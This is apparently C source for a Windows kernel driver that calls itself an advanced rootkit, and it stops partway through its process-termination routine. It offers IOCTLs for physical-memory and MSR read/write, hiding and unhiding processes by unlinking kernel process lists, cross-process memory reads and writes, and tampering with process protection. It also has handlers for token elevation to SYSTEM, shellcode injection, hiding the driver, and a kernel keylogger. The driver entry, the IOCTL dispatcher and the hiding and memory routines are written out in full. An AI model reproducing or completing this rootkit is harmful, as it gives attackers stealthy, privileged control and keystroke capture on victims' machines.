#include <ntddk.h>
#include <wdm.h>
#include <ntstrsafe.h>
#include <ntimage.h>
#include <intrin.h>

// =====================================================
// CONSTANTS AND DEFINITIONS
// =====================================================

#define DEVICE_NAME L"\\Device\\Rootkit"
#define SYMBOLIC_LINK L"\\??\\Rootkit"

// Standard IOCTLs
#define IOCTL_GET_SYSTEM_INFO       CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_READ_PHYSICAL_MEM     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_WRITE_PHYSICAL_MEM    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Advanced Rootkit IOCTLs
#define IOCTL_HIDE_PROCESS          CTL_CODE(FILE_DEVICE_UNKNOWN, 0x900, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_UNHIDE_PROCESS        CTL_CODE(FILE_DEVICE_UNKNOWN, 0x901, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_READ_PROC_MEMORY      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x902, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_WRITE_PROC_MEMORY     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x903, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_PROTECT_PROCESS       CTL_CODE(FILE_DEVICE_UNKNOWN, 0x904, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_TERMINATE_PROCESS     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x905, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_ELEVATE_PROCESS       CTL_CODE(FILE_DEVICE_UNKNOWN, 0x906, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_INJECT_SHELLCODE      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x907, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_HIDE_DRIVER           CTL_CODE(FILE_DEVICE_UNKNOWN, 0x908, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_GET_KERNEL_MODULE     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x909, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_READ_MSR              CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90A, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_WRITE_MSR             CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90B, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_ENUMERATE_HANDLES     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90D, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KEYLOG_START          CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90E, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KEYLOG_STOP           CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90F, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KEYLOG_READ           CTL_CODE(FILE_DEVICE_UNKNOWN, 0x910, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_GET_PROCESS_BASE      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x911, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Windows Offsets (Windows 10/11 x64)
#define EPROCESS_ACTIVEPROCESSLINKS_OFFSET  0x448
#define EPROCESS_IMAGEFILENAME_OFFSET       0x5a8
#define EPROCESS_UNIQUEPROCESSID_OFFSET     0x440
#define EPROCESS_TOKEN_OFFSET               0x4b8
#define EPROCESS_PROTECTION_OFFSET          0x87a
#define EPROCESS_SIGNATURELEVEL_OFFSET      0x878
#define EPROCESS_SECTIONBASEADDRESS_OFFSET  0x520
#define KPROCESS_DIRECTORYBASE_OFFSET       0x28

// =====================================================
// UNDOCUMENTED STRUCTURES AND DECLARATIONS
// =====================================================

// KAPC_STATE structure
typedef struct _KAPC_STATE {
    LIST_ENTRY ApcListHead[2];
    PKPROCESS Process;
    BOOLEAN KernelApcInProgress;
    BOOLEAN KernelApcPending;
    BOOLEAN UserApcPending;
} KAPC_STATE, * PKAPC_STATE, ** PPKAPC_STATE;

// Process functions
extern "C" {

    NTKERNELAPI NTSTATUS PsLookupProcessByProcessId(
        _In_ HANDLE ProcessId,
        _Outptr_ PEPROCESS* Process
    );

    NTKERNELAPI PVOID PsGetProcessSectionBaseAddress(
        _In_ PEPROCESS Process
    );

    NTKERNELAPI VOID KeStackAttachProcess(
        _In_ PEPROCESS Process,
        _Out_ PKAPC_STATE ApcState
    );

    NTKERNELAPI VOID KeUnstackDetachProcess(
        _In_ PKAPC_STATE ApcState
    );

    NTKERNELAPI NTSTATUS ObOpenObjectByPointer(
        _In_ PVOID Object,
        _In_ ULONG HandleAttributes,
        _In_opt_ PACCESS_STATE PassedAccessState,
        _In_ ACCESS_MASK DesiredAccess,
        _In_opt_ POBJECT_TYPE ObjectType,
        _In_ KPROCESSOR_MODE AccessMode,
        _Out_ PHANDLE Handle
    );

    extern POBJECT_TYPE* PsProcessType;

    // Virtual memory functions
    NTSYSAPI NTSTATUS NTAPI ZwAllocateVirtualMemory(
        _In_ HANDLE ProcessHandle,
        _Inout_ PVOID* BaseAddress,
        _In_ ULONG_PTR ZeroBits,
        _Inout_ PSIZE_T RegionSize,
        _In_ ULONG AllocationType,
        _In_ ULONG Protect
    );

    NTSYSAPI NTSTATUS NTAPI ZwFreeVirtualMemory(
        _In_ HANDLE ProcessHandle,
        _Inout_ PVOID* BaseAddress,
        _Inout_ PSIZE_T RegionSize,
        _In_ ULONG FreeType
    );

    // System information
    typedef enum _SYSTEM_INFORMATION_CLASS {
        SystemModuleInformation = 11,
        SystemHandleInformation = 16,
        SystemExtendedHandleInformation = 64
    } SYSTEM_INFORMATION_CLASS;

    NTSYSAPI NTSTATUS NTAPI ZwQuerySystemInformation(
        _In_ SYSTEM_INFORMATION_CLASS SystemInformationClass,
        _Out_writes_bytes_opt_(SystemInformationLength) PVOID SystemInformation,
        _In_ ULONG SystemInformationLength,
        _Out_opt_ PULONG ReturnLength
    );

} // extern "C"

// =====================================================
// STRUCTURES
// =====================================================

typedef struct _SYSTEM_INFO_DATA {
    ULONG ProcessorCount;
    LARGE_INTEGER TickCount;
    SIZE_T TotalPhysicalMemory;
    ULONG_PTR KernelBase;
} SYSTEM_INFO_DATA, * PSYSTEM_INFO_DATA;

typedef struct _PHYSICAL_MEMORY_REQUEST {
    PHYSICAL_ADDRESS PhysicalAddress;
    ULONG Length;
} PHYSICAL_MEMORY_REQUEST, * PPHYSICAL_MEMORY_REQUEST;

typedef struct _PROCESS_MEMORY_OPERATION {
    ULONG ProcessId;
    PVOID Address;
    SIZE_T Size;
} PROCESS_MEMORY_OPERATION, * PPROCESS_MEMORY_OPERATION;

typedef struct _PROCESS_PROTECT_REQUEST {
    ULONG ProcessId;
    UCHAR ProtectionLevel;
    UCHAR SignatureLevel;
} PROCESS_PROTECT_REQUEST, * PPROCESS_PROTECT_REQUEST;

typedef struct _SHELLCODE_INJECTION {
    ULONG ProcessId;
    ULONG ShellcodeSize;
    UCHAR Shellcode[4096];
} SHELLCODE_INJECTION, * PSHELLCODE_INJECTION;

typedef struct _MSR_OPERATION {
    ULONG MsrRegister;
    ULONG64 Value;
} MSR_OPERATION, * PMSR_OPERATION;

typedef struct _KERNEL_MODULE_INFO {
    ULONG_PTR BaseAddress;
    ULONG Size;
    CHAR ModuleName[256];
} KERNEL_MODULE_INFO, * PKERNEL_MODULE_INFO;

typedef struct _PROCESS_BASE_REQUEST {
    ULONG ProcessId;
    ULONG_PTR BaseAddress;
} PROCESS_BASE_REQUEST, * PPROCESS_BASE_REQUEST;

// Hidden process tracking
typedef struct _HIDDEN_PROCESS_ENTRY {
    LIST_ENTRY ListEntry;
    ULONG ProcessId;
    PLIST_ENTRY OriginalFlink;
    PLIST_ENTRY OriginalBlink;
} HIDDEN_PROCESS_ENTRY, * PHIDDEN_PROCESS_ENTRY;

// System module structures
typedef struct _SYSTEM_MODULE_ENTRY {
    HANDLE Section;
    PVOID MappedBase;
    PVOID ImageBase;
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR FullPathName[256];
} SYSTEM_MODULE_ENTRY, * PSYSTEM_MODULE_ENTRY;

typedef struct _SYSTEM_MODULE_INFORMATION {
    ULONG Count;
    SYSTEM_MODULE_ENTRY Module[1];
} SYSTEM_MODULE_INFORMATION, * PSYSTEM_MODULE_INFORMATION;

// Keylogger structures
#define MAX_KEYLOG_BUFFER 4096

typedef struct _KEYLOG_ENTRY {
    LARGE_INTEGER Timestamp;
    USHORT VirtualKey;
    USHORT ScanCode;
    ULONG Flags;
    CHAR ProcessName[16];
} KEYLOG_ENTRY, * PKEYLOG_ENTRY;

typedef struct _KEYLOG_BUFFER {
    KSPIN_LOCK Lock;
    ULONG ReadIndex;
    ULONG WriteIndex;
    ULONG Count;
    KEYLOG_ENTRY Entries[MAX_KEYLOG_BUFFER];
} KEYLOG_BUFFER, * PKEYLOG_BUFFER;

// =====================================================
// GLOBAL VARIABLES
// =====================================================

LIST_ENTRY g_HiddenProcessList;
KSPIN_LOCK g_HiddenProcessListLock;

PKEYLOG_BUFFER g_KeylogBuffer = NULL;
BOOLEAN g_KeylogEnabled = FALSE;

// =====================================================
// FUNCTION PROTOTYPES
// =====================================================
extern "C" {
    DRIVER_UNLOAD DriverUnload;
    DRIVER_DISPATCH DeviceCreate;
    DRIVER_DISPATCH DeviceClose;
    DRIVER_DISPATCH DeviceControl;
}

// Core rootkit functions
NTSTATUS HideProcess(ULONG ProcessId);
NTSTATUS UnhideProcess(ULONG ProcessId);
NTSTATUS ReadProcessMemoryEx(ULONG ProcessId, PVOID Address, PVOID Buffer, SIZE_T Size);
NTSTATUS WriteProcessMemoryEx(ULONG ProcessId, PVOID Address, PVOID Buffer, SIZE_T Size);
NTSTATUS ProtectProcessEx(ULONG ProcessId, UCHAR ProtectionLevel, UCHAR SignatureLevel);
NTSTATUS TerminateProcessByPid(ULONG ProcessId);
NTSTATUS ElevateProcessToSystem(ULONG ProcessId);
NTSTATUS InjectShellcode(ULONG ProcessId, PVOID Shellcode, SIZE_T Size);
NTSTATUS HideDriverFromList();
NTSTATUS GetKernelModule(PCHAR ModuleName, PKERNEL_MODULE_INFO ModuleInfo);
NTSTATUS GetProcessBaseAddress(ULONG ProcessId, PULONG_PTR BaseAddress);
ULONG_PTR GetKernelBase();
ULONG_PTR GetProcessDirectoryBase(PEPROCESS Process);

// Keylogger functions
NTSTATUS StartKeylogger();
NTSTATUS StopKeylogger();
NTSTATUS ReadKeylogBuffer(PVOID OutputBuffer, ULONG BufferSize, PULONG BytesReturned);

// =====================================================
// DRIVER ENTRY POINT
// =====================================================
extern "C" NTSTATUS DriverEntry(
    _In_ PDRIVER_OBJECT DriverObject,
    _In_ PUNICODE_STRING RegistryPath
)
{
    UNREFERENCED_PARAMETER(RegistryPath);

    NTSTATUS status;
    PDEVICE_OBJECT deviceObject = NULL;
    UNICODE_STRING deviceName;
    UNICODE_STRING symbolicLink;

    DbgPrint("[Rootkit] ==========================================\n");
    DbgPrint("[Rootkit] ADVANCED KERNEL ROOTKIT LOADING...\n");
    DbgPrint("[Rootkit] ==========================================\n");

    // Initialize hidden process list
    InitializeListHead(&g_HiddenProcessList);
    KeInitializeSpinLock(&g_HiddenProcessListLock);

    RtlInitUnicodeString(&deviceName, DEVICE_NAME);
    RtlInitUnicodeString(&symbolicLink, SYMBOLIC_LINK);

    // Create device
    status = IoCreateDevice(
        DriverObject,
        0,
        &deviceName,
        FILE_DEVICE_UNKNOWN,
        FILE_DEVICE_SECURE_OPEN,
        FALSE,
        &deviceObject
    );

    if (!NT_SUCCESS(status)) {
        DbgPrint("[Rootkit] ERROR: IoCreateDevice failed (0x%X)\n", status);
        return status;
    }

    // Create symbolic link
    status = IoCreateSymbolicLink(&symbolicLink, &deviceName);
    if (!NT_SUCCESS(status)) {
        DbgPrint("[Rootkit] ERROR: IoCreateSymbolicLink failed (0x%X)\n", status);
        IoDeleteDevice(deviceObject);
        return status;
    }

    // Set dispatch routines
    DriverObject->MajorFunction[IRP_MJ_CREATE] = DeviceCreate;
    DriverObject->MajorFunction[IRP_MJ_CLOSE] = DeviceClose;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = DeviceControl;
    DriverObject->DriverUnload = DriverUnload;

    deviceObject->Flags |= DO_BUFFERED_IO;
    deviceObject->Flags &= ~DO_DEVICE_INITIALIZING;

    DbgPrint("[Rootkit] Driver loaded successfully!\n");
    DbgPrint("[Rootkit] Device: %wZ\n", &deviceName);
    DbgPrint("[Rootkit] Kernel Base: 0x%p\n", (PVOID)GetKernelBase());
    DbgPrint("[Rootkit] ==========================================\n");

    return STATUS_SUCCESS;
}

// =====================================================
// DRIVER UNLOAD
// =====================================================
extern "C" VOID DriverUnload(_In_ PDRIVER_OBJECT DriverObject)
{
    UNICODE_STRING symbolicLink;
    KIRQL oldIrql;

    DbgPrint("[Rootkit] Unloading driver...\n");

    // Stop keylogger if running
    if (g_KeylogEnabled) {
        StopKeylogger();
    }

    // Restore all hidden processes
    KeAcquireSpinLock(&g_HiddenProcessListLock, &oldIrql);

    while (!IsListEmpty(&g_HiddenProcessList)) {
        PLIST_ENTRY entry = RemoveHeadList(&g_HiddenProcessList);
        PHIDDEN_PROCESS_ENTRY hiddenEntry = CONTAINING_RECORD(entry, HIDDEN_PROCESS_ENTRY, ListEntry);

        DbgPrint("[Rootkit] Restoring process %u\n", hiddenEntry->ProcessId);
        UnhideProcess(hiddenEntry->ProcessId);

        ExFreePoolWithTag(hiddenEntry, 'dpiH');
    }

    KeReleaseSpinLock(&g_HiddenProcessListLock, oldIrql);

    // Delete symbolic link and device
    RtlInitUnicodeString(&symbolicLink, SYMBOLIC_LINK);
    IoDeleteSymbolicLink(&symbolicLink);

    if (DriverObject->DeviceObject != NULL) {
        IoDeleteDevice(DriverObject->DeviceObject);
    }

    DbgPrint("[Rootkit] Driver unloaded successfully!\n");
}

// =====================================================
// DISPATCH ROUTINES
// =====================================================
extern "C" NTSTATUS DeviceCreate(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);

    DbgPrint("[Rootkit] Client connected\n");

    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);

    return STATUS_SUCCESS;
}

extern "C" NTSTATUS DeviceClose(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);

    DbgPrint("[Rootkit] Client disconnected\n");

    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);

    return STATUS_SUCCESS;
}

// =====================================================
// DEVICE CONTROL HANDLER
// =====================================================
extern "C" NTSTATUS DeviceControl(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);

    NTSTATUS status = STATUS_SUCCESS;
    PIO_STACK_LOCATION stackLocation;
    ULONG controlCode;
    PVOID inputBuffer;
    PVOID outputBuffer;
    ULONG inputBufferLength;
    ULONG outputBufferLength;
    ULONG bytesReturned = 0;

    stackLocation = IoGetCurrentIrpStackLocation(Irp);
    controlCode = stackLocation->Parameters.DeviceIoControl.IoControlCode;

    inputBuffer = Irp->AssociatedIrp.SystemBuffer;
    outputBuffer = Irp->AssociatedIrp.SystemBuffer;
    inputBufferLength = stackLocation->Parameters.DeviceIoControl.InputBufferLength;
    outputBufferLength = stackLocation->Parameters.DeviceIoControl.OutputBufferLength;

    DbgPrint("[Rootkit] IOCTL: 0x%X\n", controlCode);

    switch (controlCode) {

    case IOCTL_GET_SYSTEM_INFO:
    {
        if (outputBufferLength < sizeof(SYSTEM_INFO_DATA)) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }

        PSYSTEM_INFO_DATA sysInfo = (PSYSTEM_INFO_DATA)outputBuffer;

        sysInfo->ProcessorCount = KeQueryActiveProcessorCountEx(ALL_PROCESSOR_GROUPS);
        KeQueryTickCount(&sysInfo->TickCount);
        sysInfo->KernelBase = GetKernelBase();

        PHYSICAL_MEMORY_RANGE* memRanges = MmGetPhysicalMemoryRanges();
        if (memRanges != NULL) {
            sysInfo->TotalPhysicalMemory = 0;
            for (SIZE_T i = 0; memRanges[i].BaseAddress.QuadPart != 0 ||
                memRanges[i].NumberOfBytes.QuadPart != 0; i++) {
                sysInfo->TotalPhysicalMemory += memRanges[i].NumberOfBytes.QuadPart;
            }
            ExFreePool(memRanges);
        }

        bytesReturned = sizeof(SYSTEM_INFO_DATA);
        break;
    }

    case IOCTL_READ_PHYSICAL_MEM:
    {
        if (inputBufferLength < sizeof(PHYSICAL_MEMORY_REQUEST)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        PPHYSICAL_MEMORY_REQUEST request = (PPHYSICAL_MEMORY_REQUEST)inputBuffer;

        if (outputBufferLength < request->Length) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }

        PVOID virtualAddress = MmMapIoSpace(
            request->PhysicalAddress,
            request->Length,
            MmNonCached
        );

        if (virtualAddress == NULL) {
            status = STATUS_UNSUCCESSFUL;
            break;
        }

        __try {
            RtlCopyMemory(outputBuffer, virtualAddress, request->Length);
            bytesReturned = request->Length;
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            status = STATUS_UNSUCCESSFUL;
        }

        MmUnmapIoSpace(virtualAddress, request->Length);
        break;
    }

    case IOCTL_WRITE_PHYSICAL_MEM:
    {
        if (inputBufferLength < sizeof(PHYSICAL_MEMORY_REQUEST)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        PPHYSICAL_MEMORY_REQUEST request = (PPHYSICAL_MEMORY_REQUEST)inputBuffer;
        PVOID writeData = (PUCHAR)inputBuffer + sizeof(PHYSICAL_MEMORY_REQUEST);

        PVOID virtualAddress = MmMapIoSpace(
            request->PhysicalAddress,
            request->Length,
            MmNonCached
        );

        if (virtualAddress == NULL) {
            status = STATUS_UNSUCCESSFUL;
            break;
        }

        __try {
            RtlCopyMemory(virtualAddress, writeData, request->Length);
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            status = STATUS_UNSUCCESSFUL;
        }

        MmUnmapIoSpace(virtualAddress, request->Length);
        break;
    }

    case IOCTL_HIDE_PROCESS:
    {
        if (inputBufferLength < sizeof(ULONG)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        ULONG processId = *(PULONG)inputBuffer;
        status = HideProcess(processId);
        break;
    }

    case IOCTL_UNHIDE_PROCESS:
    {
        if (inputBufferLength < sizeof(ULONG)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        ULONG processId = *(PULONG)inputBuffer;
        status = UnhideProcess(processId);
        break;
    }

    case IOCTL_READ_PROC_MEMORY:
    {
        if (inputBufferLength < sizeof(PROCESS_MEMORY_OPERATION)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        PPROCESS_MEMORY_OPERATION memOp = (PPROCESS_MEMORY_OPERATION)inputBuffer;

        if (outputBufferLength < memOp->Size) {
            status = STATUS_BUFFER_TOO_SMALL;
            break;
        }

        status = ReadProcessMemoryEx(memOp->ProcessId, memOp->Address,
            outputBuffer, memOp->Size);

        if (NT_SUCCESS(status)) {
            bytesReturned = (ULONG)memOp->Size;
        }
        break;
    }

    case IOCTL_WRITE_PROC_MEMORY:
    {
        if (inputBufferLength < sizeof(PROCESS_MEMORY_OPERATION)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        PPROCESS_MEMORY_OPERATION memOp = (PPROCESS_MEMORY_OPERATION)inputBuffer;
        PVOID writeData = (PUCHAR)inputBuffer + sizeof(PROCESS_MEMORY_OPERATION);

        status = WriteProcessMemoryEx(memOp->ProcessId, memOp->Address,
            writeData, memOp->Size);
        break;
    }

    case IOCTL_PROTECT_PROCESS:
    {
        if (inputBufferLength < sizeof(PROCESS_PROTECT_REQUEST)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        PPROCESS_PROTECT_REQUEST protectReq = (PPROCESS_PROTECT_REQUEST)inputBuffer;
        status = ProtectProcessEx(protectReq->ProcessId, protectReq->ProtectionLevel,
            protectReq->SignatureLevel);
        break;
    }

    case IOCTL_TERMINATE_PROCESS:
    {
        if (inputBufferLength < sizeof(ULONG)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        ULONG processId = *(PULONG)inputBuffer;
        status = TerminateProcessByPid(processId);
        break;
    }

    case IOCTL_ELEVATE_PROCESS:
    {
        if (inputBufferLength < sizeof(ULONG)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        ULONG processId = *(PULONG)inputBuffer;
        status = ElevateProcessToSystem(processId);
        break;
    }

    case IOCTL_INJECT_SHELLCODE:
    {
        if (inputBufferLength < sizeof(SHELLCODE_INJECTION)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        PSHELLCODE_INJECTION injection = (PSHELLCODE_INJECTION)inputBuffer;
        status = InjectShellcode(injection->ProcessId, injection->Shellcode,
            injection->ShellcodeSize);
        break;
    }

    case IOCTL_HIDE_DRIVER:
    {
        status = HideDriverFromList();
        break;
    }

    case IOCTL_GET_KERNEL_MODULE:
    {
        if (inputBufferLength < 256 || outputBufferLength < sizeof(KERNEL_MODULE_INFO)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        PCHAR moduleName = (PCHAR)inputBuffer;
        PKERNEL_MODULE_INFO moduleInfo = (PKERNEL_MODULE_INFO)outputBuffer;

        status = GetKernelModule(moduleName, moduleInfo);

        if (NT_SUCCESS(status)) {
            bytesReturned = sizeof(KERNEL_MODULE_INFO);
        }
        break;
    }

    case IOCTL_GET_PROCESS_BASE:
    {
        if (inputBufferLength < sizeof(ULONG) ||
            outputBufferLength < sizeof(PROCESS_BASE_REQUEST)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        ULONG processId = *(PULONG)inputBuffer;
        PPROCESS_BASE_REQUEST baseReq = (PPROCESS_BASE_REQUEST)outputBuffer;

        baseReq->ProcessId = processId;
        status = GetProcessBaseAddress(processId, &baseReq->BaseAddress);

        if (NT_SUCCESS(status)) {
            bytesReturned = sizeof(PROCESS_BASE_REQUEST);
        }
        break;
    }

    case IOCTL_READ_MSR:
    {
        if (inputBufferLength < sizeof(ULONG) || outputBufferLength < sizeof(ULONG64)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        ULONG msrRegister = *(PULONG)inputBuffer;

        __try {
            *(PULONG64)outputBuffer = __readmsr(msrRegister);
            bytesReturned = sizeof(ULONG64);
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            status = STATUS_UNSUCCESSFUL;
        }
        break;
    }

    case IOCTL_WRITE_MSR:
    {
        if (inputBufferLength < sizeof(MSR_OPERATION)) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }

        PMSR_OPERATION msrOp = (PMSR_OPERATION)inputBuffer;

        __try {
            __writemsr(msrOp->MsrRegister, msrOp->Value);
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            status = STATUS_UNSUCCESSFUL;
        }
        break;
    }

    case IOCTL_KEYLOG_START:
    {
        status = StartKeylogger();
        break;
    }

    case IOCTL_KEYLOG_STOP:
    {
        status = StopKeylogger();
        break;
    }

    case IOCTL_KEYLOG_READ:
    {
        status = ReadKeylogBuffer(outputBuffer, outputBufferLength, &bytesReturned);
        break;
    }

    default:
        status = STATUS_INVALID_DEVICE_REQUEST;
        break;
    }

    Irp->IoStatus.Status = status;
    Irp->IoStatus.Information = bytesReturned;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);

    return status;
}

// =====================================================
// ROOTKIT IMPLEMENTATION
// =====================================================

NTSTATUS HideProcess(ULONG ProcessId)
{
    PEPROCESS process = NULL;
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)ProcessId, &process);

    if (!NT_SUCCESS(status)) {
        return status;
    }

    PLIST_ENTRY processLinks = (PLIST_ENTRY)((PUCHAR)process + EPROCESS_ACTIVEPROCESSLINKS_OFFSET);
    PLIST_ENTRY originalFlink = processLinks->Flink;
    PLIST_ENTRY originalBlink = processLinks->Blink;

    PLIST_ENTRY flink = processLinks->Flink;
    PLIST_ENTRY blink = processLinks->Blink;

    flink->Blink = blink;
    blink->Flink = flink;

    processLinks->Flink = processLinks;
    processLinks->Blink = processLinks;

    PHIDDEN_PROCESS_ENTRY entry = (PHIDDEN_PROCESS_ENTRY)ExAllocatePool2(
        POOL_FLAG_NON_PAGED, sizeof(HIDDEN_PROCESS_ENTRY), 'dpiH');

    if (entry) {
        entry->ProcessId = ProcessId;
        entry->OriginalFlink = originalFlink;
        entry->OriginalBlink = originalBlink;

        KIRQL oldIrql;
        KeAcquireSpinLock(&g_HiddenProcessListLock, &oldIrql);
        InsertTailList(&g_HiddenProcessList, &entry->ListEntry);
        KeReleaseSpinLock(&g_HiddenProcessListLock, oldIrql);
    }

    ObDereferenceObject(process);
    return STATUS_SUCCESS;
}

NTSTATUS UnhideProcess(ULONG ProcessId)
{
    KIRQL oldIrql;
    PHIDDEN_PROCESS_ENTRY hiddenEntry = NULL;

    KeAcquireSpinLock(&g_HiddenProcessListLock, &oldIrql);

    for (PLIST_ENTRY entry = g_HiddenProcessList.Flink;
        entry != &g_HiddenProcessList;
        entry = entry->Flink) {

        PHIDDEN_PROCESS_ENTRY current = CONTAINING_RECORD(entry, HIDDEN_PROCESS_ENTRY, ListEntry);
        if (current->ProcessId == ProcessId) {
            hiddenEntry = current;
            RemoveEntryList(&current->ListEntry);
            break;
        }
    }

    KeReleaseSpinLock(&g_HiddenProcessListLock, oldIrql);

    if (!hiddenEntry) {
        return STATUS_NOT_FOUND;
    }

    PEPROCESS process = NULL;
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)ProcessId, &process);

    if (NT_SUCCESS(status)) {
        PLIST_ENTRY processLinks = (PLIST_ENTRY)((PUCHAR)process + EPROCESS_ACTIVEPROCESSLINKS_OFFSET);

        processLinks->Flink = hiddenEntry->OriginalFlink;
        processLinks->Blink = hiddenEntry->OriginalBlink;

        hiddenEntry->OriginalFlink->Blink = processLinks;
        hiddenEntry->OriginalBlink->Flink = processLinks;

        ObDereferenceObject(process);
    }

    ExFreePoolWithTag(hiddenEntry, 'dpiH');
    return status;
}

NTSTATUS ReadProcessMemoryEx(ULONG ProcessId, PVOID Address, PVOID Buffer, SIZE_T Size)
{
    PEPROCESS process = NULL;
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)ProcessId, &process);

    if (!NT_SUCCESS(status)) {
        return status;
    }

    KAPC_STATE apcState;
    KeStackAttachProcess(process, &apcState);

    __try {
        ProbeForRead(Address, Size, 1);
        RtlCopyMemory(Buffer, Address, Size);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        status = GetExceptionCode();
    }

    KeUnstackDetachProcess(&apcState);
    ObDereferenceObject(process);

    return status;
}

NTSTATUS WriteProcessMemoryEx(ULONG ProcessId, PVOID Address, PVOID Buffer, SIZE_T Size)
{
    PEPROCESS process = NULL;
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)ProcessId, &process);

    if (!NT_SUCCESS(status)) {
        return status;
    }

    KAPC_STATE apcState;
    KeStackAttachProcess(process, &apcState);

    __try {
        PMDL mdl = IoAllocateMdl(Address, (ULONG)Size, FALSE, FALSE, NULL);
        if (mdl) {
            __try {
                MmProbeAndLockPages(mdl, KernelMode, IoWriteAccess);

                PVOID mappedAddress = MmMapLockedPagesSpecifyCache(
                    mdl, KernelMode, MmNonCached, NULL, FALSE, NormalPagePriority);

                if (mappedAddress) {
                    RtlCopyMemory(mappedAddress, Buffer, Size);
                    MmUnmapLockedPages(mappedAddress, mdl);
                }
                else {
                    status = STATUS_UNSUCCESSFUL;
                }

                MmUnlockPages(mdl);
            }
            __except (EXCEPTION_EXECUTE_HANDLER) {
                status = GetExceptionCode();
            }

            IoFreeMdl(mdl);
        }
        else {
            status = STATUS_INSUFFICIENT_RESOURCES;
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        status = GetExceptionCode();
    }

    KeUnstackDetachProcess(&apcState);
    ObDereferenceObject(process);

    return status;
}

NTSTATUS ProtectProcessEx(ULONG ProcessId, UCHAR ProtectionLevel, UCHAR SignatureLevel)
{
    PEPROCESS process = NULL;
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)ProcessId, &process);

    if (!NT_SUCCESS(status)) {
        return status;
    }

    PUCHAR protection = (PUCHAR)process + EPROCESS_PROTECTION_OFFSET;
    *protection = ProtectionLevel;

    PUCHAR signature = (PUCHAR)process + EPROCESS_SIGNATURELEVEL_OFFSET;
    *signature = SignatureLevel;

    ObDereferenceObject(process);
    return STATUS_SUCCESS;
}

NTSTATUS TerminateProcessByPid(ULONG ProcessId)
{
    PEPROCESS process = NULL;
    NTSTATUS status = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)ProcessId, &process);

    if (!NT_SUCCESS(status)) {
        return status;
    }

    HANDLE processHandle = NULL;
    status = ObOpenObjectByPointer(process, OBJ_KERNEL_HANDLE, NULL,
        PROCESS_ALL_ACCESS, *PsProcessType,
